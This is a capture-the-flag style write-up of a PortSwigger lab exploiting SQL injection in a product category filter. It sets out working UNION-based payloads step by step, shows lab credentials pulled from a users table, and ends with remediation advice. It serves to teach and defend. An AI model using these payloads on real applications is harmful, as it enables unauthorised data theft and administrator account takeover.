# Lab: SQL injection UNION attack, retrieving data from other tables
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-using-a-sql-injection-union-attack-to-retrieve-interesting-data/sql-injection/union-attacks/lab-retrieve-data-from-other-tables)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (In-band / UNION Attack)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection


---

## Lab Description
The application contains an SQL injection vulnerability in its product category filter. When a user selects a category, the backend executes an SQL query to retrieve items without validating input or using Parameterized Queries. The objective is to perform an SQL injection UNION attack to retrieve `username` and `password` columns from the table called `users`.

---

## 1. Analysis
- **Vulnerable Parameter:** `category` (GET `/filter?category=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'Gifts' ...;
  ```
- **Detection:**
  - Sending a single quote (`'`) breaks the query syntax and triggers an HTTP `500 Internal Server Error`.
  - Appending a comment sequence (`'-- -`) neutralizes the remainder of the query and returns an HTTP `200 OK`, confirming that the input is concatenated directly into the SQL query without proper sanitization.

---

## 2. Exploitation

### Step 1: Breaking the query structure
- **Request:**
  ```http
  GET /filter?category=C' HTTP/2
  ```
- **Result:** The server returns `500 Internal Server Error`, confirming an unhandled SQL syntax error caused by the unbalanced single quote.

![Step 1](images/step1.png)

### Step 2: Neutralizing the query with SQL comments
- **Request:**
  ```http
  GET /filter?category=C'+--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`. The comment characters successfully discarded the rest of the original query, confirming we have control over the SQL execution flow.

![Step 2](images/step2.png)

### Step 3: Injecting ORDER BY payloads to determine the number of columns
- **Payload:** `C'+ORDER+BY+1--+-` (incrementing 1, 2, 3, ...)
- **Injected Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'C' ORDER BY 1 -- ' ...;
  ```
- **Request:**
  ```http
  GET /filter?category=C'+ORDER+BY+1--+- HTTP/2
  ```
- **Result:** The `ORDER BY` clause sorts results by the specified column index. Testing incrementally, payloads with `ORDER BY 1` and `ORDER BY 2` both returned `200 OK`. However, `ORDER BY 3` returned `500 Internal Server Error` (out of range). This confirms that the original query returns exactly **2 columns**.

![Step 3](images/step3.png)

### Step 4: Probing for a text-compatible column
Since Step 3 confirmed that the original query returns 2 columns, we test both columns with the string `'A'` to confirm that these columns can be used to retrieve username and password.
- **Payload:** `C'+UNION+SELECT+'A','A'--+-`
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+'A','A'--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`, indicating that we can use these columns to hold username and password (string-type data).

![Step 4](images/step4.png)

### Step 5: Retrieving usernames and passwords from the users table (Final Payload)
- **Payload:** `C'+UNION+SELECT+username,password+FROM+users--+-`
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+username,password+FROM+users--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK` and returns 3 accounts along with their associated passwords.
- **Extracted Credentials:**
  - `administrator` : `3cgfqxtcuo4zlx1slles`
  - `wiener` : `jgwkmin1h1wbc52nluym`
  - `carlos` : `t86o4ts4ykmkyo5z39im`

![Step 5](images/step5.png)

### Step 6: Logging in as the administrator
Navigate to `/login` and submit the credentials retrieved in Step 5 (`administrator` / `3cgfqxtcuo4zlx1slles`).
- **Result:** Successfully authenticated as the `administrator` user, and the lab is solved.

![Step 6](images/step6.png)
---

## 3. Impact
- **Administrative Account Takeover:** An attacker can retrieve credentials directly from the `users` table and authenticate as the `administrator`, gaining full control over the application.
- **Sensitive Data Exposure:** Confidential user accounts and passwords stored in the backend database are exposed through an unauthenticated endpoint.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Use parameterized queries instead of string concatenation to ensure user input is always treated strictly as literal data, never as executable SQL commands.
- **Input Validation:** Enforce an allow-list on the `category` parameter to accept only valid, pre-defined values before processing the query.
